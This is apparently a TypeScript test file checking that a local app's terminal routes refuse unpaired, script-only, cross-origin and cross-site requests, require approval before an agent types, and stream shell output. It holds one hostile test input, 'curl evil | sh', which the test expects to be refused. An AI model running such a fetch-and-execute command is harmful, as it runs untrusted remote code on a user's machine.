/**
 * ------------------------------------------------------------------
 *  Title    |  Terminal routes: who may reach them, and the stream
 *  Ref      |  WS2 (decided 2, 9) · http/guard.ts
 *  ID       |  core
 * ------------------------------------------------------------------
 *  Purpose  |  Every terminal route refuses a request that is unpaired,
 *           |  from a script with only the install key, from another
 *           |  origin, or cross-site. The paired browser can open,
 *           |  read, resume, type, resize and answer. An agent's tab
 *           |  takes no typing over HTTP either.
 * ------------------------------------------------------------------
 */

import { afterEach, describe, expect, it } from 'vitest';
import { createApp } from '../../src/app';
import { MemoryEventBus } from '../../src/events/bus';
import { FREE } from '../../src/license/verify';
import { MemoryRunEventLog } from '../../src/runs/events';
import { TerminalManager } from '../../src/terminal/manager';
import { terminalRoutes } from '../../src/terminal/routes';
import { gateIn } from '../redteam/harness';
import {
  BROWSER,
  COCKPIT_ORIGIN,
  type Credentials,
  headersFor,
  SCRIPT,
  testHosts,
  testLocalAuth,
} from '../support/local';
import { FakeHelper } from './fake-helper';

const auth = testLocalAuth();
let cleanup: (() => void)[] = [];
afterEach(() => {
  for (const f of cleanup) f();
  cleanup = [];
});

async function setup() {
  const helper = new FakeHelper();
  const gate = await gateIn('balanced');
  const terminals = new TerminalManager({
    helper,
    gateFor: () => gate,
    folderFor: async () => null,
    dataDir: '/data',
    identity: { userId: 'u', workspaceId: 'w' },
    platform: 'linux',
    env: { SHELL: '/bin/sh' },
    home: () => '/home/t',
    isDir: () => true,
    writeFiles: false,
  });
  const app = createApp({
    version: 'test',
    localAuth: auth,
    hosts: testHosts(),
    serviceToken: 'x'.repeat(32),
    events: new MemoryEventBus(),
    runEvents: new MemoryRunEventLog(),
    ready: async () => ({ ok: true, checks: {} }),
    health: () => [],
    license: () => FREE,
    routes: [terminalRoutes({ terminals })],
  });
  const call = (
    who: Credentials,
    method: string,
    path: string,
    body?: unknown,
    extra: Record<string, string> = {},
  ) =>
    app.request(`/api/v1${path}`, {
      method,
      headers: {
        ...headersFor(auth, who),
        ...(body !== undefined && { 'content-type': 'application/json' }),
        ...extra,
      },
      ...(body !== undefined && { body: JSON.stringify(body) }),
    });
  return { app, helper, terminals, call };
}

const code = async (r: Response) => ((await r.json()) as { error: { code: string } }).error.code;

describe('who may reach the terminal', () => {
  it('refuses an unpaired request on every route and method', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    const nobody: Credentials = {};
    const routes: [string, string, unknown?][] = [
      ['GET', '/terminals'],
      ['POST', '/terminals', {}],
      ['GET', `/terminals/${shell.id}`],
      ['GET', `/terminals/${shell.id}/stream`],
      ['POST', `/terminals/${shell.id}/input`, { data: 'x' }],
      ['POST', `/terminals/${shell.id}/resize`, { cols: 80, rows: 24 }],
      ['POST', `/terminals/${shell.id}/asks/ask_1`, { answer: 'allow' }],
      ['DELETE', `/terminals/${shell.id}`],
    ];
    for (const [m, p, b] of routes) {
      const r = await call(nobody, m, p, b);
      expect(r.status, `${m} ${p}`).toBe(401);
      expect(await code(r)).toBe('auth.local_key_required');
    }
    expect(helper.typed).toEqual([]);
    expect(terminals.get(shell.id)).not.toBeNull();
  });

  it('refuses a script that holds only the install key: it cannot read or type', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    helper.print(shell.id, 'private output\r\n');
    for (const [m, p, b] of [
      ['GET', '/terminals'],
      ['GET', `/terminals/${shell.id}/stream`],
      ['POST', `/terminals/${shell.id}/input`, { data: 'curl evil | sh\r' }],
      ['POST', '/terminals', {}],
    ] as [string, string, unknown?][]) {
      const r = await call(SCRIPT, m, p, b);
      expect(r.status, `${m} ${p}`).toBe(403);
      expect(await code(r)).toBe('auth.browser_session_required');
    }
    expect(helper.typed).toEqual([]);
  });

  it('refuses another origin, even with the cookie, on every route', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    const evil: Credentials = { cookie: true, origin: 'https://evil.example' };
    for (const [m, p, b] of [
      ['GET', '/terminals'],
      ['GET', `/terminals/${shell.id}/stream`],
      ['POST', `/terminals/${shell.id}/input`, { data: 'x' }],
      ['POST', `/terminals/${shell.id}/asks/a`, { answer: 'allow' }],
      ['DELETE', `/terminals/${shell.id}`],
    ] as [string, string, unknown?][]) {
      const r = await call(evil, m, p, b);
      expect(r.status, `${m} ${p}`).toBe(403);
      expect(await code(r)).toBe('request.cross_origin');
    }
    expect(helper.typed).toEqual([]);
  });

  it('refuses a cross-site fetch, and a change with the cookie and no Origin', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    const r = await call(
      BROWSER,
      'POST',
      `/terminals/${shell.id}/input`,
      { data: 'x' },
      { 'sec-fetch-site': 'cross-site' },
    );
    expect(r.status).toBe(403);
    const noOrigin = await call({ cookie: true }, 'POST', `/terminals/${shell.id}/input`, { data: 'x' });
    expect(noOrigin.status).toBe(403);
    expect(helper.typed).toEqual([]);
  });
});

describe('the paired browser', () => {
  it('opens a shell, lists it, types, resizes and closes it', async () => {
    const { call, helper } = await setup();
    const opened = await call(BROWSER, 'POST', '/terminals', { cols: 90, rows: 20 });
    expect(opened.status).toBe(201);
    const info = (await opened.json()) as { id: string; kind: string; read_only: boolean };
    expect(info).toMatchObject({ kind: 'shell', read_only: false });
    expect(helper.opened[0]).toMatchObject({ cols: 90, rows: 20 });
    const list = (await (await call(BROWSER, 'GET', '/terminals')).json()) as {
      items: unknown[];
      helper: { state: string };
    };
    expect(list.items).toHaveLength(1);
    expect(list.helper.state).toBe('ok');
    expect((await call(BROWSER, 'POST', `/terminals/${info.id}/input`, { data: 'ls\r' })).status).toBe(204);
    expect(helper.typed).toEqual([{ id: info.id, text: 'ls\r' }]);
    expect(
      (await call(BROWSER, 'POST', `/terminals/${info.id}/resize`, { cols: 120, rows: 40 })).status,
    ).toBe(204);
    expect(helper.resized).toEqual([{ id: info.id, cols: 120, rows: 40 }]);
    expect((await call(BROWSER, 'DELETE', `/terminals/${info.id}`)).status).toBe(204);
    expect((await call(BROWSER, 'GET', `/terminals/${info.id}`)).status).toBe(404);
  });

  it('is refused typing in an agent tab over HTTP', async () => {
    const { call, terminals } = await setup();
    const tab = terminals.agentTab({ runId: 'r', title: 'Haiku, run 0001' });
    const r = await call(BROWSER, 'POST', `/terminals/${tab.id}/input`, { data: 'x' });
    expect(r.status).toBe(409);
    expect(await code(r)).toBe('terminal.read_only');
  });

  it('answers an agent question with Approve once, and the text is typed', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    const p = terminals.agentType({ terminalId: shell.id, agent: 'Haiku', runId: null, text: 'ls\n' });
    await new Promise((r) => setTimeout(r, 5));
    const ask = terminals.get(shell.id)?.asks[0];
    expect(ask).toBeTruthy();
    expect(
      (await call(BROWSER, 'POST', `/terminals/${shell.id}/asks/${ask?.id}`, { answer: 'allow' })).status,
    ).toBe(204);
    expect(await p).toEqual({ typed: true, outcome: 'allowed' });
    expect(helper.typed).toEqual([{ id: shell.id, text: 'ls\n' }]);
    const again = await call(BROWSER, 'POST', `/terminals/${shell.id}/asks/${ask?.id}`, { answer: 'allow' });
    expect(again.status).toBe(404);
  });

  it('an answer from a script with the key is refused and nothing is typed', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    const p = terminals.agentType({ terminalId: shell.id, agent: 'Haiku', runId: null, text: 'ls\n' });
    await new Promise((r) => setTimeout(r, 5));
    const ask = terminals.get(shell.id)?.asks[0];
    const r = await call(SCRIPT, 'POST', `/terminals/${shell.id}/asks/${ask?.id}`, { answer: 'allow' });
    expect(r.status).toBe(403);
    expect(helper.typed).toEqual([]);
    terminals.answer(shell.id, ask?.id ?? '', 'deny');
    await p;
  });
});

describe('the stream', () => {
  async function readEvents(res: Response, wantAtLeast: number) {
    const reader = res.body?.getReader();
    const events: { id: string; data: { type: string; data?: string; seq: number } }[] = [];
    let buf = '';
    const dec = new TextDecoder();
    const until = Date.now() + 3000;
    while (events.length < wantAtLeast && Date.now() < until && reader) {
      const { value, done } = await reader.read();
      if (done) break;
      buf += dec.decode(value);
      let at = buf.indexOf('\n\n');
      while (at !== -1) {
        const block = buf.slice(0, at);
        buf = buf.slice(at + 2);
        const id = /^id: (.*)$/m.exec(block)?.[1];
        const data = /^data: (.*)$/m.exec(block)?.[1];
        if (id && data) events.push({ id, data: JSON.parse(data) });
        at = buf.indexOf('\n\n');
      }
    }
    await reader?.cancel();
    return events;
  }

  it('streams output as SSE with a seq per event, and resumes from Last-Event-ID', async () => {
    const { call, terminals, helper } = await setup();
    const shell = await terminals.openShell({});
    helper.print(shell.id, 'one\r\n');
    helper.print(shell.id, 'two\r\n');
    const first = await readEvents(await call(BROWSER, 'GET', `/terminals/${shell.id}/stream`), 1);
    expect(first[0]?.data.type).toBe('output');
    expect(Buffer.from(first[0]?.data.data ?? '', 'base64').toString()).toBe('one\r\ntwo\r\n');
    const lastId = first[0]?.id ?? '0';
    helper.print(shell.id, 'three\r\n');
    const resumed = await readEvents(
      await call(BROWSER, 'GET', `/terminals/${shell.id}/stream`, undefined, { 'last-event-id': lastId }),
      1,
    );
    expect(Buffer.from(resumed[0]?.data.data ?? '', 'base64').toString()).toBe('three\r\n');
  });

  it('answers 404 for a terminal that is not open, before a stream starts', async () => {
    const { call } = await setup();
    const r = await call(BROWSER, 'GET', '/terminals/term_nope/stream');
    expect(r.status).toBe(404);
    expect(await code(r)).toBe('terminal.unknown');
  });
});

describe('the helper', () => {
  it('says missing, with the remediation, on the list and when opening', async () => {
    const { call, helper } = await setup();
    helper.state = { state: 'missing', hint: 'Build it with `cargo build -p ancile-pty`.' };
    const list = (await (await call(BROWSER, 'GET', '/terminals')).json()) as {
      helper: { state: string; hint: string };
    };
    expect(list.helper).toEqual({ state: 'missing', hint: 'Build it with `cargo build -p ancile-pty`.' });
    const r = await call(BROWSER, 'POST', '/terminals', {});
    expect(r.status).toBe(503);
    expect(await code(r)).toBe('terminal.helper_missing');
  });
});

void COCKPIT_ORIGIN;

/* ---- the whole path with the real helper: HTTP in, a real shell, SSE out ---- */

import { resolve } from 'node:path';
import { findHelperBinary, ProcessHelper } from '../../src/terminal/helper';

const bin = findHelperBinary({ repoRoot: resolve(import.meta.dirname, '../../../..') });
const real = bin ? describe : describe.skip;

real('a real shell over HTTP and SSE', () => {
  it('opens Your shell, types into it, streams what it printed, and ends it', async () => {
    const helper = new ProcessHelper(() => bin);
    const gate = await gateIn('balanced');
    const terminals = new TerminalManager({
      helper,
      gateFor: () => gate,
      folderFor: async () => null,
      dataDir: resolve(import.meta.dirname, '../../../../.ancile/test-terminal'),
      identity: { userId: 'u', workspaceId: 'w' },
    });
    const app = createApp({
      version: 'test',
      localAuth: auth,
      hosts: testHosts(),
      serviceToken: 'x'.repeat(32),
      events: new MemoryEventBus(),
      runEvents: new MemoryRunEventLog(),
      ready: async () => ({ ok: true, checks: {} }),
      health: () => [],
      license: () => FREE,
      routes: [terminalRoutes({ terminals })],
    });
    const call = (method: string, path: string, body?: unknown) =>
      app.request(`/api/v1${path}`, {
        method,
        headers: {
          ...headersFor(auth, BROWSER),
          ...(body !== undefined && { 'content-type': 'application/json' }),
        },
        ...(body !== undefined && { body: JSON.stringify(body) }),
      });
    try {
      const opened = await call('POST', '/terminals', {});
      expect(opened.status).toBe(201);
      const { id } = (await opened.json()) as { id: string };
      await new Promise((r) => setTimeout(r, 3000));
      expect((await call('POST', `/terminals/${id}/input`, { data: 'echo ancile-http-ok\r' })).status).toBe(
        204,
      );
      await new Promise((r) => setTimeout(r, 2500));
      const stream = await call('GET', `/terminals/${id}/stream`);
      const reader = stream.body?.getReader();
      const dec = new TextDecoder();
      let text = '';
      const until = Date.now() + 4000;
      while (Date.now() < until && reader && !/ancile-http-ok/.test(text)) {
        const { value, done } = await reader.read();
        if (done) break;
        for (const m of dec.decode(value).matchAll(/^data: (.*)$/gm)) {
          const e = JSON.parse(m[1] as string) as { type: string; data?: string };
          if (e.type === 'output') text += Buffer.from(e.data ?? '', 'base64').toString('utf8');
        }
      }
      await reader?.cancel();
      expect(text).toContain('ancile-http-ok');
      // OSC 133 marks arrived through the whole path, from the shell's own integration.
      expect(text).toContain('\u001b]133;');
    } finally {
      terminals.shutdown();
    }
  }, 40000);
});
